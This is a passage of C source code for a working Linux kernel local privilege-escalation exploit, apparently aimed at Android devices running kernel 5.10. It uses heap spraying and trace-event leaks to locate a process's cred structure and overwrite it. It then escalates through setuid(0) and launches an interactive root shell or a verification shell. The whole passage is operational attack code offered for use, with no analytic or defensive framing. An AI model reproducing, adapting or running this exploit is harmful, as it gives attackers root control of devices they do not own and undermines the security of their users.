    int per = g_pool_n / SPRAY_THREADS;

    for (int i = 0; i < SPRAY_THREADS; i++) {
        args[i].payload = payload;
        args[i].sock_first = i * per;
        args[i].sock_count = per;
        args[i].cpu = 3 + (i % 3);
        pthread_create(&th[i], NULL, spray_thread, &args[i]);
    }

    long t1 = now_ms();
    int hit = 0;

    while (!hit && now_ms() - t1 < 3000) {
        for (int cpu = 0; cpu < 8 && !hit; cpu++) {
            long m = read_fd(g_rawfd[cpu], raw, 32u << 20);
            int k = m > 0 ? parse_events(raw, (size_t)m, evs, 400000) : 0;

            for (int j = 0; j < k; j++)
                if (evs[j].type == g_ev_page_alloc && evs[j].order == 1 &&
                    evs[j].pfn == slab_pfn && (evs[j].gfp & 0x400000))
                    hit = 1;
        }
        if (!hit)
            usleep(50);
    }
    atomic_store(&g_stop_spray, 1);
    for (int i = 0; i < SPRAY_THREADS; i++)
        pthread_join(th[i], NULL);
    trace_stop();
    for (int cpu = 0; cpu < 8 && !hit; cpu++) {
        long m = read_fd(g_rawfd[cpu], raw, 32u << 20);
        int k = m > 0 ? parse_events(raw, (size_t)m, evs, 400000) : 0;

        for (int j = 0; j < k; j++)
            if (evs[j].type == g_ev_page_alloc && evs[j].order == 1 &&
                evs[j].pfn == slab_pfn && (evs[j].gfp & 0x400000))
                hit = 1;
    }
    logf("[+] plant%d burst hit=%d after %ldms\n", tag, hit, now_ms() - t1);
    if (!hit) {
        logf("[-] plant%d burst missed; holding zombie\n", tag);
        g_held++;
        return;
    }

    /* Let the winning write finish copying into the reclaimed page. */
    usleep(5000);
    int st = 0;

    if (waitpid(T, &st, 0) == T)
        logf("[+] plant%d reaped status=%#x\n", tag, st);
    res->V = V;
    res->A = V + NODE_OFF;
    res->slab_pfn = slab_pfn;
    res->ok = 1;
    free(payload);
}

/* ------------------------------------------------------------------ */
/* cred leak                                                           */
/* ------------------------------------------------------------------ */

/*
 * The child execs this binary to escape the worker's address space, then
 * blocks.  Exec's own prepare_exec_creds() allocation is ambiguous: the
 * kernel may make short-lived copies around an exec (SELinux, binfmt, ...),
 * and picking the wrong one leaves the real cred untouched.
 *
 * Instead we trace a separate, deliberately *cred-changing* syscall.  A
 * plain sys_setuid() on 5.10 always does prepare_creds() before checking
 * permission, and on success commit_creds() makes that exact object
 * current->cred.  With getuid() == geteuid() == 2000 the syscall is
 * permitted (kuid == old->uid) and allocates exactly one cred_jar object.
 * The child blocks after it, so the leaked address is the live cred.
 */
static unsigned long long leak_cred(unsigned char *raw, struct ev *evs,
                                    pid_t *out_pid, int *out_go, int *out_st,
                                    int shell_mode)
{
    for (int attempt = 0; attempt < 4; attempt++) {
        int go[2], st[2];
        pid_t p;
        int hval = 0, got_h = 0, got_h2 = 0;

        if (pipe(go) || pipe(st))
            return 0;
        p = fork();
        if (p == 0) {
            int g2, s2;
            char ch;

            close(go[1]);
            close(st[0]);
            g2 = fcntl(go[0], F_DUPFD, 20);
            s2 = fcntl(st[1], F_DUPFD, 20);
            if (g2 < 0 || s2 < 0)
                _exit(125);
            close(go[0]);
            close(st[1]);
            dup2(g2, 3);
            close(g2);
            dup2(s2, 4);
            close(s2);
            pin(g_cpu);
            if (read(3, &ch, 1) != 1)
                _exit(126);
            {
                char *const av[] = { (char *)"/proc/self/exe", (char *)"wait",
                                     (char *)(shell_mode ? "shell" : "verify"),
                                     NULL };
                char *const ep[] = { (char *)"PATH=/system/bin:/system/xbin", NULL };

                execve("/proc/self/exe", av, ep);
            }
            _exit(127);
        }
        if (p < 0) {
            close(go[0]);
            close(go[1]);
            close(st[0]);
            close(st[1]);
            return 0;
        }
        close(go[0]);
        close(st[1]);

        /* Phase 1: let the exec finish with tracing off. */
        if (write(go[1], "A", 1) != 1)
            logf("[!] leak go write failed\n");
        {
            struct pollfd pf = { .fd = st[0], .events = POLLIN };

            if (poll(&pf, 1, 3000) > 0 &&
                read(st[0], &hval, sizeof(hval)) == sizeof(hval) &&
                hval == CHILD_HELLO)
                got_h = 1;
        }
        if (!got_h) {
            logf("[cred] attempt=%d child=%d no hello (%s)\n",
                 attempt, p, strerror(errno));
            close(go[1]);
            close(st[0]);
            kill(p, SIGKILL);
            waitpid(p, NULL, 0);
            continue;
        }

        /*
         * Phase 2: trace exactly one setuid(getuid()) in the blocked child.
         * Its prepare_creds() is the only cred_jar allocation on this path,
         * and commit_creds() installs it, so it is guaranteed live.
         */
        trace_start();
        if (write(go[1], "B", 1) != 1)
            logf("[!] leak phase2 write failed\n");
        hval = 0;
        {
            struct pollfd pf = { .fd = st[0], .events = POLLIN };

            if (poll(&pf, 1, 3000) > 0 &&
                read(st[0], &hval, sizeof(hval)) == sizeof(hval) &&
                hval == CHILD_HELLO)
                got_h2 = 1;
        }
        trace_stop();
        if (!got_h2) {
            logf("[cred] attempt=%d child=%d no phase2 hello (%s)\n",
                 attempt, p, strerror(errno));
            close(go[1]);
            close(st[0]);
            kill(p, SIGKILL);
            waitpid(p, NULL, 0);
            continue;
        }

        long n = read_cpu(g_cpu, raw, 48u << 20);
        int c = n > 0 ? parse_events(raw, (size_t)n, evs, 400000) : 0;
        unsigned long long R = 0, site = 0;
        int nr = 0;

        for (int i = 0; i < c; i++) {
            if (evs[i].type != g_ev_kmem_alloc)
                continue;
            if (evs[i].pid != (int)p)
                continue;
            if (evs[i].req != CRED_REQ || evs[i].alloc != CRED_ALLOC)
                continue;
            if (g_cred_low21 && (evs[i].site & 0x1fffff) != g_cred_low21)
                continue;
            /*
             * sys_setuid() allocates exactly one cred and commits it.  Take
             * the first (and normally only) match; later same-size
             * allocations on this path would be unrelated.
             */
            if (!R) {
                R = evs[i].ptr;
                site = evs[i].site;
            }
            nr++;
        }
        if (R) {
            g_cred_low21 = (unsigned)(site & 0x1fffff);
            logf("[+] cred=%#llx site_low21=%#x matches=%d\n",
                 R, g_cred_low21, nr);
            *out_pid = p;
            *out_go = go[1];
            *out_st = st[0];
            return R;
        }
        logf("[-] attempt=%d child=%d no cred alloc recs=%d\n",
             attempt, p, c);
        close(go[1]);
        close(st[0]);
        kill(p, SIGKILL);
        waitpid(p, NULL, 0);
    }
    return 0;
}

/* ------------------------------------------------------------------ */
/* child / worker                                                      */
/* ------------------------------------------------------------------ */

static int wait_child_main(int shell_mode)
{
    struct child_report rep;
    char ch;
    int hello = CHILD_HELLO;

    logf("[child] enter pid=%d ppid=%d\n", getpid(), getppid());
    (void)signal(SIGPIPE, SIG_IGN);
    pin(g_cpu);

    /*
     * The exec got us into a clean address space.  Report phase 1, then let
     * the parent trace a single setuid(getuid()): sys_setuid() always calls
     * prepare_creds() on 5.10 and commit_creds() installs it, so the object
     * the parent leaks is unambiguously current->cred.  Report phase 2 and
     * block until the rb_erase write has been planted.
     */
    logf("[child] ready pid=%d\n", getpid());
    if (write(4, &hello, sizeof(hello)) != sizeof(hello))
        _exit(130);
    if (read(3, &ch, 1) != 1)
        _exit(131);
    {
        uid_t u = (uid_t)syscall(SYS_getuid);

        logf("[child] setuid(getuid()) uid=%d\n", (int)u);
        errno = 0;
        if (syscall(SYS_setuid, u) != 0) {
            logf("[-] setuid(getuid()) failed errno=%d\n", errno);
            _exit(134);
        }
    }
    if (write(4, &hello, sizeof(hello)) != sizeof(hello))
        _exit(132);
    if (read(3, &ch, 1) != 1)
        _exit(133);
    close(3);

    memset(&rep, 0, sizeof(rep));
    rep.magic = CHILD_MAGIC;
    rep.uid = (int)syscall(SYS_getuid);
    rep.euid = (int)syscall(SYS_geteuid);
    logf("[child] woke uid=%d euid=%d\n", rep.uid, rep.euid);

    errno = 0;
    rep.setuid_ret = (int)syscall(SYS_setuid, 0);
    rep.setuid_errno = errno;
    {
        uid_t ru = 0, eu = 0, su = 0;

        getresuid(&ru, &eu, &su);
        rep.ruid = (int)ru;
        rep.reuid = (int)eu;
        rep.rsuid = (int)su;
    }
    (void)write(4, &rep, sizeof(rep));
    close(4);
    logf("[child] setuid(0)=%d errno=%d resuid=%d/%d/%d\n",
         rep.setuid_ret, rep.setuid_errno, rep.ruid, rep.reuid, rep.rsuid);
    if (rep.setuid_ret != 0 || rep.reuid != 0) {
        logf("[-] escalation failed; cred write did not land\n");
        _exit(3);
    }

    {
        char *const envp[] = { (char *)"PATH=/system/bin:/system/xbin", NULL };

        if (shell_mode) {
            char *const av[] = { (char *)"sh", (char *)"-i", NULL };

            execve("/system/bin/sh", av, envp);
        } else {
            char *const av[] = { (char *)"sh", (char *)"-c",
                (char *)"id; cat /proc/self/attr/current; "
                        "echo ROOT_SHELL_OK", NULL };

            execve("/system/bin/sh", av, envp);
        }
    }
    logf("[-] shell exec failed errno=%d\n", errno);
    _exit(5);
}

static int worker_main(int argc, char **argv)
{
    unsigned char *raw;
    struct ev *evs;
    int shell_mode = 0, leak_only = 0, ids_mode = 0;
    int argi = 1;

    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc > argi && !strcmp(argv[argi], "wait"))
        return wait_child_main(argc > argi + 1 && !strcmp(argv[argi + 1], "shell"));
    if (argc > argi && !strcmp(argv[argi], "shell")) {
        shell_mode = 1;
        argi++;
    } else if (argc > argi && !strcmp(argv[argi], "leak")) {
        leak_only = 1;
        argi++;
    } else if (argc > argi && !strcmp(argv[argi], "ids")) {
        ids_mode = 1;
        argi++;
    } else if (argc > argi && !strcmp(argv[argi], "verify")) {
        argi++;
    }

    raw = malloc(48u << 20);
    evs = malloc(sizeof(*evs) * 400000);
    if (!raw || !evs)
        return 1;

    pin(g_cpu);
    wr(TR "/buffer_size_kb", "8192");

    if (discover_event_ids() != 0) {
        logf("[-] trace event id probe failed\n");
        return 1;
    }
    enable_exploit_events();
    logf("[+] pid=%d cpu=%d\n", getpid(), g_cpu);
    kick_rss();
    usleep(50000);

    g_base = calibrate_base(raw, evs);
    if (!g_base) {
        logf("[-] base calibration failed\n");
        return 1;
    }
    logf("[+] base=%#llx\n", g_base);

    if (ids_mode) {
        /* Timer slab identity. */
        trace_start();
        for (int i = 0; i < 1024; i++) {
            struct sigevent ev;
            timer_t t;

            memset(&ev, 0, sizeof(ev));
            ev.sigev_notify = SIGEV_NONE;
            if (timer_create(CLOCK_THREAD_CPUTIME_ID, &ev, &t))
                break;
        }
        usleep(3000);
        trace_stop();
        long n = read_cpu(g_cpu, raw, 48u << 20);
        int c = n > 0 ? parse_events(raw, (size_t)n, evs, 400000) : 0;
        int nt = 0;

        for (int i = 0; i < c; i++)
            if (evs[i].type == g_ev_kmem_alloc &&
                evs[i].pid == (int)getpid() &&
                evs[i].req == TIMER_ALLOC && evs[i].alloc == TIMER_ALLOC) {
                if (nt == 0)
                    logf("[ids] timer site=%#llx low21=%#x req=%llu alloc=%llu\n",
                         evs[i].site, (unsigned)(evs[i].site & 0x1fffff),
                         evs[i].req, evs[i].alloc);
                nt++;
            }
        logf("[ids] timer allocs=%d node_off=%#llx slab_order=1 (8K, 31 obj)\n",
             nt, NODE_OFF);
        if (nt > 0) {
            unsigned long long slab = evs[0].ptr & ~0x1fffULL;
            int own = 0;

            for (int i = 0; i < c; i++)
                if (evs[i].type == g_ev_kmem_alloc &&
                    evs[i].pid == (int)getpid() &&
                    evs[i].req == TIMER_ALLOC &&
                    (evs[i].ptr & ~0x1fffULL) == slab)
                    own++;
            logf("[ids] first_slab=%#llx own=%d\n", slab, own);
        }

        /* Cred slab identity via exec + setuid. */
        pid_t C = -1;
        int go_fd = -1, st_fd = -1;
        unsigned long long R = leak_cred(raw, evs, &C, &go_fd, &st_fd, 0);

        if (R) {
            logf("[ids] cred=%#llx target=%#llx cred_req=%#llx cred_alloc=%#llx "
                 "cred_low21=%#x\n",
                 R, R + CRED_UID_OFF, CRED_REQ, CRED_ALLOC, g_cred_low21);
            close(go_fd);
            close(st_fd);
            kill(C, SIGKILL);
            waitpid(C, NULL, 0);
        } else {
            logf("[-] ids: cred leak failed\n");
        }
        logf("[ids] done\n");
        return 0;
    }

    prefill_timers(PREFILL_TIMERS);

    pid_t C = -1;
    int go_fd = -1, st_fd = -1;
    unsigned long long R = leak_cred(raw, evs, &C, &go_fd, &st_fd, shell_mode);

    if (!R) {
        logf("[-] cred leak failed\n");
        return 1;
    }
    logf("[+] child=%d cred=%#llx target=%#llx\n", C, R, R + CRED_UID_OFF);
    if (leak_only) {
        close(go_fd);
        close(st_fd);
        kill(C, SIGKILL);
        waitpid(C, NULL, 0);
        logf("[+] leak-only run complete\n");
        return 0;
    }

    ensure_pool();
    ensure_raw();

    struct plant_res r;

    memset(&r, 0, sizeof(r));
    for (int a = 0; a < 3 && !r.ok; a++) {
        logf("[+] plant attempt %d/3\n", a + 1);
        run_plant(R, 1, &r, raw, evs);
    }
    if (!r.ok)
        park_forever("no successful plant");
    logf("[+] cred write landed, waking child\n");

    if (write(go_fd, "A", 1) != 1)
        logf("[!] child wake write failed\n");
    close(go_fd);

    {
        struct child_report rep;
        struct pollfd pf = { .fd = st_fd, .events = POLLIN };
        ssize_t rn = -1;

        if (poll(&pf, 1, 10000) > 0)
            rn = read(st_fd, &rep, sizeof(rep));
        close(st_fd);
        if (rn == (ssize_t)sizeof(rep) && rep.magic == CHILD_MAGIC) {
            logf("[+] child report uid=%d euid=%d setuid(0)=%d errno=%d "
                 "resuid=%d/%d/%d\n",
                 rep.uid, rep.euid, rep.setuid_ret, rep.setuid_errno,
                 rep.ruid, rep.reuid, rep.rsuid);
            if (rep.setuid_ret != 0 || rep.reuid != 0)
                logf("[!] child did not reach euid 0\n");
        } else {
            logf("[!] child report missing (n=%zd)\n", rn);
        }
    }

    {
        int st = 0;

        if (waitpid(C, &st, 0) == C)
            logf("[+] child exit status=%#x\n", st);
    }
    if (g_held)
        park_forever("root shell finished; failed-plant zombies are held");
    logf("[+] done\n");
    return 0;
}

int main(int argc, char **argv)
{
    (void)signal(SIGPIPE, SIG_IGN);
    (void)signal(SIGCHLD, SIG_DFL);
    /* Empty argv is the exec target used by the victim and the cred child. */
    if (argc > 0 && argv[0] && argv[0][0] == '\0')
        _exit(42);
    if (argc > 1 && argv[1] && !strcmp(argv[1], "wait"))
        return worker_main(argc, argv);
    return worker_main(argc, argv);
}
